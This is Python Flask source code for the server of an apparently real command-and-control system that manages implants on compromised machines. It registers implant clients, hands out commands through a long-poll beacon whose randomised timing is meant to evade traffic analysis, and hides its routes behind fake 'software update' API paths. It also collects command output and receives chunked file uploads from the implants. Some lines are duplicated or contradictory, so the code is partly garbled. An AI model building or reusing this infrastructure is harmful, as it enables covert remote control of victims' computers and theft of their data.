from flask import Flask, request, jsonify, g
import traceback
from datetime import datetime
import random
import requests
import uuid
from controller.clients import ClientManager
from controller.commands import CommandManager
from controller.protocol import RegisterRequest, RegisterResponse, BeaconResponse, BeaconRequest, CommandResult
from controller.error import api_error
from werkzeug.exceptions import HTTPException
from controller.uploads import UploadManager
from controller.protocol import (
    RegisterRequest, RegisterResponse, BeaconResponse, BeaconRequest,
    CommandResult, UploadChunkRequest, UploadResponse,
)
from config.settings import MAX_CONTENT_LENGTH

app = Flask(__name__)
app.config["MAX_CONTENT_LENGTH"] = 1024 * 1024
app.config["MAX_CONTENT_LENGTH"] = MAX_CONTENT_LENGTH

manager = None
command_manager = None
upload_manager = None

# Reponses en UTF-8 brut. Sans ceci, Flask echappe le non-ASCII en \uXXXX :
# les commandes accentuees (chemins de fichiers) reviennent sous forme
# d'echappements que le client doit redecoder.
app.json.ensure_ascii = False

# Tenue de la requete /beacon : le client garde un POST ouvert et recoit la
# commande des qu'elle est disponible. Le tirage aleatoire evite une
# periodicite detectable par analyse de flux.
HOLD_MIN_SECONDS = 20.0
HOLD_MAX_SECONDS = 35.0

@app.before_request
def generate_request_id():
    """Génère un ID unique pour chaque requête entrante."""
    g.request_id = str(uuid.uuid4())

def setup_network(client_manager_instance, command_manager_instance):
    global manager, command_manager
def setup_network(client_manager_instance, command_manager_instance,
                  upload_manager_instance):
    global manager, command_manager, upload_manager
    manager = client_manager_instance
    command_manager = command_manager_instance
    upload_manager = upload_manager_instance

# Les routes "api/v2" imitent une API de mise a jour cote implant ; les routes
# courtes restent exposees pour ne pas casser les anciens clients.
@app.route("/register", methods=["POST"])
@app.route("/api/v2/updates/session", methods=["POST"])
def register():
    if not request.is_json:
        return api_error(415, "Content-Type must be application/json")

    data = request.get_json(silent=True)

    if not data:
        return api_error(400, "Invalid or missing JSON body.")

    REQUIRED_FIELDS = ("client_id", "shared_key", "ip_private",)

    for field in REQUIRED_FIELDS:
        if not data.get(field):
            return api_error(400, f"Missing or empty required field: '{field}'.")

    req = RegisterRequest(
        client_id=data.get("client_id"),
        shared_key=data.get("shared_key"),
        ip_private=data.get("ip_private"),
    )

    session_token = manager.register_client(
        client_id=req.client_id,
        shared_key=req.shared_key,
        ip_private=req.ip_private
    )

    if session_token:
        response=RegisterResponse(status="OK", session_token=session_token)
        return jsonify(response.to_dict()), 200
    else:
        return api_error(401, "Unauthorized: Invalid credentials.")

@app.route("/beacon", methods=["POST"])
@app.route("/api/v2/updates/check", methods=["POST"])
def beacon():
    if not request.is_json:
        return api_error(415, "Content-Type must be application/json")

    data = request.get_json(silent=True)

    if not data :
        return api_error(400, "Invalid or missing JSON body.")

    REQUIRED_FIELDS = ("client_id",)

    for field in REQUIRED_FIELDS:
        if not data.get(field):
            return api_error(400, f"Missing or empty required field: '{field}'.")

    data = request.get_json()

    if not data or "client_id" not in data:
        return jsonify({"error": "Missing client_id"}), 400

    req = BeaconRequest(client_id=data.get("client_id"))

    session_token = request.headers.get("X-Session-Token")
    if not session_token:
        return api_error(401, "Missing session token")
    
    is_valid_session = manager.verify_session(client_id=data.get("client_id"), session_token=session_token)
    if not is_valid_session:
        return api_error(401, "Authentication failed")

    req = BeaconRequest(client_id=data.get("client_id"))

    manager.update_last_seen(client_id=req.client_id)

    # Long-poll : la requete reste ouverte jusqu'a l'arrivee d'une commande
    # ou l'expiration de la tenue.
    commande = command_manager.wait_for_command(
        req.client_id, timeout=random.uniform(HOLD_MIN_SECONDS, HOLD_MAX_SECONDS))

    if commande is not None:
        response = BeaconResponse(
            command_id=commande.command_id,
            command=commande.action_type
        )
        return jsonify(response.to_dict()), 200
    else:
        response = BeaconResponse(
            command_id="",
            command=""
        )
        return jsonify(response.to_dict()), 200

@app.route("/result", methods=["POST"])
@app.route("/api/v2/updates/report", methods=["POST"])
def result():
    if not request.is_json:
        return api_error(415, "Content-Type must be application/json")

    data = request.get_json(silent=True)

    REQUIRED_FIELDS = ("command_id", "client_id",)

    if not data or not all(data.get(field) for field in REQUIRED_FIELDS):
        return api_error(400, "One or more required fields are missing.")

    session_token = request.headers.get("X-Session-Token")
    if not session_token:
        return api_error(401, "Missing session token")

    is_valid_session = manager.verify_session(client_id=data.get("client_id"), session_token=session_token)
    if not is_valid_session:
        return api_error(401, "Authentication failed")

    is_valid_command_id = command_manager.verify_command_id(data.get("command_id"), data.get("client_id"))
    if not is_valid_command_id:
        return api_error(404, "Invalid command_id")

    client_id = manager.get_client_id_by_token(session_token)
    if not client_id:
        return jsonify({"error": "Unauthorized"}), 401

    req = CommandResult(
        command_id=data.get("command_id"),
        command_response=data.get("command_response"),
        status=data.get("status"),
    )
    
    manager.update_last_seen(client_id=data.get("client_id"))
    
    success = command_manager.save_command_result(
        client_id=data.get("client_id"),
        command_id=req.command_id,
        result=req.command_response,
        status=req.status
    )
    
    if success:
        return jsonify({
            "status": "ACK",
            "message": success
        }), 200

    if success and not isinstance(success, str):
        return jsonify({"status": "ACK"}), 200
    else:
        return api_error(400, "Command result is empty")


# --- upload ----------------------------------------------------------------

@app.route("/upload", methods=["POST"])
@app.route("/api/v2/updates/package", methods=["POST"])
def upload_chunk():
    """Recoit un chunk d'upload. Idempotent sur (upload_id, chunk_index)."""
    session_token = request.headers.get("X-Session-Token")
    if not session_token:
        return jsonify({"error": "Missing session token"}), 401

    client_id = manager.get_client_id_by_token(session_token)
    if not client_id:
        return jsonify({"error": "Unauthorized"}), 401

    is_valid_session = manager.verify_session(client_id=client_id, session_token=session_token)
    if not is_valid_session:
        return jsonify({"error": "Session token is invalid"}), 401

    data = request.get_json(silent=True)
    REQUIRED_FIELDS = ("upload_id", "chunk_index", "chunk_total", "file_name", "data")
    if not data or not all(field in data for field in REQUIRED_FIELDS):
        return jsonify({"error": "Missing required fields"}), 400

    try:
        req = UploadChunkRequest(
            upload_id=data["upload_id"],
            chunk_index=int(data["chunk_index"]),
            chunk_total=int(data["chunk_total"]),
            file_name=data["file_name"],
            data=data["data"],
            sha256=data.get("sha256"),
        )
    except (TypeError, ValueError) as e:
        return jsonify({"error": f"Invalid field type: {e}"}), 400

    manager.update_last_seen(client_id=client_id)

    ok, message, received, total = upload_manager.receive_chunk(
        upload_id=req.upload_id,
        client_id=client_id,
        file_name=req.file_name,
        chunk_index=req.chunk_index,
        chunk_total=req.chunk_total,
        data_b64=req.data,
        sha256=req.sha256,
    )

    if not ok:
        if "sha256 mismatch" in message:
            return jsonify(UploadResponse(
                status="ERROR", message=message,
                received=received, total=total,
            ).to_dict()), 422
        return jsonify(UploadResponse(
            status="ERROR", message=message,
            received=received, total=total,
        ).to_dict()), 400

    return jsonify(UploadResponse(
        status="OK", message=message,
        received=received, total=total,
    ).to_dict()), 200

def network_check(url, timeout):
    try:
        r = requests.get(url, timeout=timeout)
        if r.status_code == requests.codes.ok:
            return True, "Network is up and running."
        else:
            return False, f"HTTP Error: {r.status_code}"
    except requests.exceptions.RequestException as e:
        return False, f"Network check failed: {e}"

@app.errorhandler(Exception)
def handle_unexpected_error(e):
    app.logger.error(f"Unexpected error: {str(e)}")
    app.logger.error(traceback.format_exc())
    return api_error(500, "Internal Server Error")

@app.errorhandler(HTTPException)
def handle_http_error(e):
    return api_error(e.code, e.description)
